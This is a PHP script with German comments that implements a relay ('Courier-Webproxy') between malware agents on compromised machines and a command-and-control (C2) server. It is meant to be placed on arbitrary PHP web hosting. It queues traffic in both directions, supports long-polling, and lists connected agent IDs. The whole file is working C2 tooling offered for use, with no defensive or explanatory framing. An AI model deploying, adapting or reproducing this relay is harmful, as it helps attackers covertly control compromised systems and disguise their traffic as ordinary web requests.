<?php
/**
 * rev.php — Courier-Webproxy (Mailbox zwischen Agent und C2).
 *
 * Ablage auf beliebigem PHP-Webspace, z. B. http://<host>/rev/rev.php
 * Aufrufe (alle mit k=<key> und sid=<hex>, dir=up|down):
 *   a=push  POST-Body = Frames        -> in die Queue des Paares legen
 *   a=pull  ?t=<sek>                  -> Queue abholen (Long-Poll), danach leer
 *   a=list                            -> bekannte Agent-IDs
 *   a=clear ?dir=up|down              -> Queue eines Paares verwerfen
 *   a=ping                            -> Lebenszeichen
 *
 * up   = Agent  -> C2
 * down = C2     -> Agent
 */
declare(strict_types=1);

const MAX_BODY = 65536;
const MAX_QUEUE = 262144;

$key = $_GET['k'] ?? '';
$sid = strtolower($_GET['sid'] ?? '');
$act = $_GET['a'] ?? '';

header('Content-Type: application/octet-stream');
header('Cache-Control: no-store');
header('X-Peer: ' . ($_SERVER['REMOTE_ADDR'] ?? '?'));

function emit(string $s, int $code = 200): void
{
    http_response_code($code);
    header('Content-Length: ' . strlen($s));
    echo $s;
    exit;
}

if (!preg_match('/^[a-f0-9]{16,64}$/', $key) || !preg_match('/^[a-f0-9]{4,32}$/', $sid)) {
    emit('param', 400);
}
$dir = (($_GET['dir'] ?? '') === 'up') ? 'up' : 'down';

$base = __DIR__ . '/q';
if (!is_dir($base)) {
    @mkdir($base, 0777, true);
}
$file = "$base/{$key}_{$sid}_{$dir}";
$lock = "$file.lock";

if ($act === 'clear') {
    // eine Queue eines Paares verwerfen (z. B. alte Frames nach Agent-Neustart)
    @unlink("$base/{$key}_{$sid}_" . ((($_GET['dir'] ?? '') === 'up') ? 'up' : 'down'));
    emit('ok');
}

if ($act === 'ping') {
    emit('ok');
}

function with_lock(string $lock, callable $fn)
{
    $fh = fopen($lock, 'c');
    if (!$fh) {
        return null;
    }
    flock($fh, LOCK_EX);
    $res = $fn();
    flock($fh, LOCK_UN);
    fclose($fh);
    return $res;
}

if ($act === 'push') {
    $body = file_get_contents('php://input', false, null, 0, MAX_BODY);
    if ($body === false || $body === '') {
        emit('empty', 400);
    }
    $stored = with_lock($lock, function () use ($file, $body) {
        if (is_file($file) && filesize($file) > MAX_QUEUE) {
            return false;                       // Rueckstau: Rest verwerfen
        }
        $fh = fopen($file, 'ab');
        if (!$fh) {
            return false;
        }
        fwrite($fh, $body);
        fflush($fh);
        fclose($fh);
        return true;
    });
    emit($stored ? 'ok' : 'full');
}

if ($act === 'pull') {
    $wait = max(0, min(25, (int)($_GET['t'] ?? 0)));
    $end = microtime(true) + $wait;
    do {
        $data = with_lock($lock, function () use ($file) {
            if (!is_file($file) || filesize($file) === 0) {
                return null;
            }
            $tmp = $file . '.' . getmypid() . '.tmp';
            if (!@rename($file, $tmp)) {
                return null;
            }
            $blob = @file_get_contents($tmp);
            @unlink($tmp);
            return ($blob === false || $blob === '') ? null : $blob;
        });
        if ($data !== null) {
            emit($data);
        }
        if (microtime(true) >= $end) {
            break;
        }
        usleep(120000);
    } while (true);
    exit;
}

if ($act === 'list') {
    $sids = [];
    foreach ((array)@glob("$base/{$key}_*_up") as $f) {
        if (preg_match('/_([a-f0-9]{4,32})_up$/', basename($f), $m)) {
            $sids[] = $m[1];
        }
    }
    emit(implode("\n", array_slice($sids, 0, 64)));
}

emit('act', 400);
